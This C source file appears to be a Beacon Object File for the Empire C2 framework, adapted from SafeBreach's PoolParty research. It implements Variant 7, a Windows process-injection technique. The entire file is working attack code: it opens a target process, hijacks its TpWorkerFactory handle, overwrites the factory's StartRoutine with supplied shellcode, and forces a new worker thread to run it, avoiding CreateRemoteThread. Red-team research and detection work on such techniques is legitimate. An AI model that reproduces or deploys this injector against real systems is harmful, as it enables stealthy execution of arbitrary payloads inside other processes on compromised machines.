/*
 * poolparty_v7.c — PoolParty Variant 7: WorkerFactory start-routine overwrite
 * Upstream: https://github.com/SafeBreach-Labs/PoolParty (BSD-3-Clause)
 * Adapted to BOF format for Empire.
 *
 * Technique: Hijacks the target process's TpWorkerFactory handle, queries it
 * to obtain the current StartRoutine address, overwrites that address with the
 * shellcode, then raises the minimum thread count by 1 to force the worker
 * factory to spawn a new thread — which executes the shellcode instead of the
 * original start routine. No CreateRemoteThread / NtCreateThreadEx needed.
 *
 * Upstream class: WorkerFactoryStartRoutineOverwrite
 */

#include <windows.h>
#include "beacon.h"

/* ── DFR declarations ─────────────────────────────────────────────────── */
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$OpenProcess(DWORD, BOOL, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$WriteProcessMemory(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$GetCurrentProcess(void);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$DuplicateHandle(HANDLE, HANDLE, HANDLE, HANDLE*, DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFree(LPVOID, SIZE_T, DWORD);

DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryInformationProcess(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryObject(HANDLE, DWORD, PVOID, ULONG, PULONG);

/* WorkerFactory NT APIs */
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtSetInformationWorkerFactory(
    HANDLE, DWORD, PVOID, ULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryInformationWorkerFactory(
    HANDLE, DWORD, PVOID, ULONG, PULONG);

/* ── Windows constants / types not available in MinGW/BOF headers ──────── */
#ifndef PROCESS_ALL_ACCESS
#define PROCESS_ALL_ACCESS      (0x001F0FFF)
#endif
#ifndef MEM_COMMIT
#define MEM_COMMIT              0x1000
#endif
#ifndef MEM_RESERVE
#define MEM_RESERVE             0x2000
#endif
#ifndef PAGE_EXECUTE_READWRITE
#define PAGE_EXECUTE_READWRITE  0x40
#endif
#ifndef PAGE_READWRITE
#define PAGE_READWRITE          0x04
#endif
#ifndef MEM_RELEASE
#define MEM_RELEASE             0x8000
#endif
#ifndef DUPLICATE_SAME_ACCESS
#define DUPLICATE_SAME_ACCESS   0x00000002
#endif
#ifndef WORKER_FACTORY_ALL_ACCESS
#define WORKER_FACTORY_ALL_ACCESS (0x001F00FF)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)
#endif
#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS          ((NTSTATUS)0x00000000L)
#endif
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status)      (((NTSTATUS)(Status)) >= 0)
#endif
#ifndef ProcessHandleInformation
#define ProcessHandleInformation 51
#endif
#ifndef ObjectTypeInformation
#define ObjectTypeInformation   2
#endif

/* WorkerFactoryBasicInformation class (query-only, class = 7) */
#ifndef WorkerFactoryBasicInformation
#define WorkerFactoryBasicInformation 7
#endif
/* WorkerFactoryThreadMinimum (set class = 4) */
#ifndef WorkerFactoryThreadMinimum
#define WorkerFactoryThreadMinimum 4
#endif

/* NtQueryInformationProcess handle-table structures */
typedef struct _PROCESS_HANDLE_TABLE_ENTRY_INFO {
    HANDLE       HandleValue;
    ULONG_PTR    HandleCount;
    ULONG_PTR    PointerCount;
    ACCESS_MASK  GrantedAccess;
    ULONG        ObjectTypeIndex;
    ULONG        HandleAttributes;
    ULONG        Reserved;
} PROCESS_HANDLE_TABLE_ENTRY_INFO, *PPROCESS_HANDLE_TABLE_ENTRY_INFO;

typedef struct _PROCESS_HANDLE_SNAPSHOT_INFORMATION {
    ULONG_PTR                       NumberOfHandles;
    ULONG_PTR                       Reserved;
    PROCESS_HANDLE_TABLE_ENTRY_INFO Handles[1];
} PROCESS_HANDLE_SNAPSHOT_INFORMATION, *PPROCESS_HANDLE_SNAPSHOT_INFORMATION;

/* NtQueryObject ObjectTypeInformation structure */
typedef struct _UNICODE_STRING_BOF {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING_BOF;

typedef struct _PUBLIC_OBJECT_TYPE_INFORMATION {
    UNICODE_STRING_BOF TypeName;
    ULONG              Reserved[22];
} PUBLIC_OBJECT_TYPE_INFORMATION, *PPUBLIC_OBJECT_TYPE_INFORMATION;

/*
 * WORKER_FACTORY_BASIC_INFORMATION — full layout from WorkerFactory.hpp.
 * We need TotalWorkerCount and StartRoutine.
 */
typedef struct _WORKER_FACTORY_BASIC_INFORMATION {
    LARGE_INTEGER   Timeout;
    LARGE_INTEGER   RetryTimeout;
    LARGE_INTEGER   IdleTimeout;
    BOOLEAN         Paused;
    BOOLEAN         TimerSet;
    BOOLEAN         QueuedToExWorker;
    BOOLEAN         MayCreate;
    BOOLEAN         CreateInProgress;
    BOOLEAN         InsertedIntoQueue;
    BOOLEAN         Shutdown;
    ULONG           BindingCount;
    ULONG           ThreadMinimum;
    ULONG           ThreadMaximum;
    ULONG           PendingWorkerCount;
    ULONG           WaitingWorkerCount;
    ULONG           TotalWorkerCount;
    ULONG           ReleaseCount;
    LONGLONG        InfiniteWaitGoal;
    PVOID           StartRoutine;
    PVOID           StartParameter;
    HANDLE          ProcessId;
    SIZE_T          StackReserve;
    SIZE_T          StackCommit;
    NTSTATUS        LastThreadCreationStatus;
} WORKER_FACTORY_BASIC_INFORMATION, *PWORKER_FACTORY_BASIC_INFORMATION;

/* ── Generic handle-hijacker ─────────────────────────────────────────── */
static HANDLE HijackHandleByTypeName_v7(HANDLE hProcess, const wchar_t* targetType,
                                        int typeLen, DWORD accessMask)
{
    NTSTATUS                                status;
    PPROCESS_HANDLE_SNAPSHOT_INFORMATION    pInfo  = NULL;
    HANDLE                                  hFound = NULL;
    HANDLE                                  hCurrent = KERNEL32$GetCurrentProcess();
    ULONG                                   infoLen  = 0x4000;
    LPVOID                                  pBuf     = NULL;

    do {
        if (pBuf) {
            KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
            pBuf = NULL;
        }
        pBuf = KERNEL32$VirtualAlloc(NULL, infoLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!pBuf) {
            BeaconPrintf(CALLBACK_ERROR,
                "[-] VirtualAlloc(%lu) failed: %lu\n",
                infoLen, KERNEL32$GetLastError());
            return NULL;
        }
        status = NTDLL$NtQueryInformationProcess(
            hProcess, (DWORD)ProcessHandleInformation,
            pBuf, infoLen, &infoLen);
        if (NT_SUCCESS(status)) break;
        infoLen += 0x1000;
    } while (status == STATUS_INFO_LENGTH_MISMATCH);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtQueryInformationProcess failed: 0x%08lx\n",
            (unsigned long)status);
        if (pBuf) KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
        return NULL;
    }

    pInfo = (PPROCESS_HANDLE_SNAPSHOT_INFORMATION)pBuf;

    for (ULONG_PTR i = 0; i < pInfo->NumberOfHandles; i++) {
        HANDLE hEntry = pInfo->Handles[i].HandleValue;
        HANDLE hDup   = NULL;

        BOOL ok = KERNEL32$DuplicateHandle(
            hProcess, hEntry, hCurrent, &hDup,
            accessMask, FALSE, 0);

        if (!ok || !hDup) continue;

        BYTE  typeBuf[512];
        ULONG typeRetLen = 0;
        status = NTDLL$NtQueryObject(
            hDup, (DWORD)ObjectTypeInformation,
            typeBuf, sizeof(typeBuf), &typeRetLen);

        if (!NT_SUCCESS(status)) {
            KERNEL32$CloseHandle(hDup);
            continue;
        }

        PPUBLIC_OBJECT_TYPE_INFORMATION pTypeInfo =
            (PPUBLIC_OBJECT_TYPE_INFORMATION)typeBuf;

        PWSTR  typeName  = pTypeInfo->TypeName.Buffer;
        USHORT typeBytes = pTypeInfo->TypeName.Length;
        USHORT wantBytes = (USHORT)(typeLen * sizeof(wchar_t));

        if (typeBytes == wantBytes && typeName != NULL) {
            BOOL match = TRUE;
            for (int c = 0; c < typeLen; c++) {
                if (typeName[c] != targetType[c]) { match = FALSE; break; }
            }
            if (match) {
                hFound = hDup;
                break;
            }
        }

        KERNEL32$CloseHandle(hDup);
    }

    KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);

    if (!hFound) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Failed to locate handle of requested type in target process\n");
    }
    return hFound;
}

/*
 * InjectViaWorkerFactoryStart: implements PoolParty Variant 7.
 *
 * Adapted from WorkerFactoryStartRoutineOverwrite::HijackHandles(),
 * AllocateShellcodeMemory(), and SetupExecution() in PoolParty.cpp.
 *
 * NOTE: Unlike the other variants, v7 does NOT allocate new memory for the
 * shellcode — instead, it writes the shellcode directly over the existing
 * StartRoutine address in the target.  This matches the upstream:
 * AllocateShellcodeMemory() returns m_WorkerFactoryInformation.StartRoutine
 * (existing page, not a new alloc).
 *
 * SetupExecution() then increments the minimum thread count by 1 to force
 * the worker factory to spawn a thread that runs our shellcode instead of
 * the original start routine.
 */
static BOOL InjectViaWorkerFactoryStart(HANDLE hProcess, LPVOID pShellcode, SIZE_T shellcodeLen)
{
    NTSTATUS status;

    /* Step 1: Hijack the target's WorkerFactory handle (TpWorkerFactory) */
    wchar_t wfType[16] = { L'T',L'p',L'W',L'o',L'r',L'k',L'e',L'r',
                           L'F',L'a',L'c',L't',L'o',L'r',L'y',L'\0' };
    HANDLE hWorkerFactory = HijackHandleByTypeName_v7(
        hProcess, wfType, 15, WORKER_FACTORY_ALL_ACCESS);
    if (!hWorkerFactory) return FALSE;

    /* Step 2: Query the worker factory for basic information */
    WORKER_FACTORY_BASIC_INFORMATION wfInfo;
    for (int i = 0; i < (int)sizeof(wfInfo); i++) ((char*)&wfInfo)[i] = 0;

    status = NTDLL$NtQueryInformationWorkerFactory(
        hWorkerFactory,
        (DWORD)WorkerFactoryBasicInformation,
        &wfInfo,
        (ULONG)sizeof(wfInfo),
        NULL);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtQueryInformationWorkerFactory failed: 0x%08lx\n",
            (unsigned long)status);
        KERNEL32$CloseHandle(hWorkerFactory);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] WorkerFactory StartRoutine in target: %p  TotalWorkerCount: %lu\n",
        wfInfo.StartRoutine, (unsigned long)wfInfo.TotalWorkerCount);

    if (!wfInfo.StartRoutine) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WorkerFactory StartRoutine is NULL — cannot overwrite\n");
        KERNEL32$CloseHandle(hWorkerFactory);
        return FALSE;
    }

    /* Step 3: Write shellcode over the StartRoutine address.
     *
     * The upstream writes directly to StartRoutine (which is executable memory
     * owned by the target).  We do the same via WriteProcessMemory.
     * If the page is not writable, WriteProcessMemory will fail; in that case
     * the caller should handle the error gracefully.
     */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, wfInfo.StartRoutine, pShellcode, shellcodeLen, NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(StartRoutine@%p) failed: %lu\n",
            wfInfo.StartRoutine, KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hWorkerFactory);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Overwrote StartRoutine at %p with %lu bytes of shellcode\n",
        wfInfo.StartRoutine, (unsigned long)shellcodeLen);

    /* Step 4: Force the worker factory to spawn a new worker thread by
     * raising the minimum thread count to TotalWorkerCount + 1.
     * The new thread will execute at the (now overwritten) StartRoutine. */
    ULONG minThreads = wfInfo.TotalWorkerCount + 1;
    status = NTDLL$NtSetInformationWorkerFactory(
        hWorkerFactory,
        (DWORD)WorkerFactoryThreadMinimum,
        &minThreads,
        (ULONG)sizeof(ULONG));

    KERNEL32$CloseHandle(hWorkerFactory);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtSetInformationWorkerFactory(ThreadMinimum=%lu) failed: 0x%08lx\n",
            (unsigned long)minThreads, (unsigned long)status);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Set WorkerFactory ThreadMinimum to %lu — new worker will execute shellcode\n",
        (unsigned long)minThreads);

    return TRUE;
}

/* ── BOF entry point ──────────────────────────────────────────────────── */
void go(char* args, int alen)
{
    datap parser;
    BeaconDataParse(&parser, args, alen);

    int   pid          = BeaconDataInt(&parser);
    int   shellcodeLen = 0;
    char* shellcode    = BeaconDataExtract(&parser, &shellcodeLen);

    if (pid <= 0 || shellcodeLen <= 0 || shellcode == NULL) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Invalid arguments: pid=%d shellcodeLen=%d\n",
            pid, shellcodeLen);
        return;
    }

    /* Open target process */
    HANDLE hProcess = KERNEL32$OpenProcess(PROCESS_ALL_ACCESS, FALSE, (DWORD)pid);
    if (!hProcess) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] OpenProcess(pid=%d) failed: %lu\n",
            pid, KERNEL32$GetLastError());
        return;
    }

    /* Variant 7: write shellcode over the WorkerFactory StartRoutine, then
     * force a new worker thread to spawn.  No separate allocation needed —
     * the injection target is the existing StartRoutine page. */
    if (!InjectViaWorkerFactoryStart(hProcess, shellcode, (SIZE_T)shellcodeLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] WorkerFactory start-routine injection failed\n");
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] PoolParty v7 (WorkerFactory StartRoutine): injected %d bytes into pid %d\n",
        shellcodeLen, pid);

    KERNEL32$CloseHandle(hProcess);
}
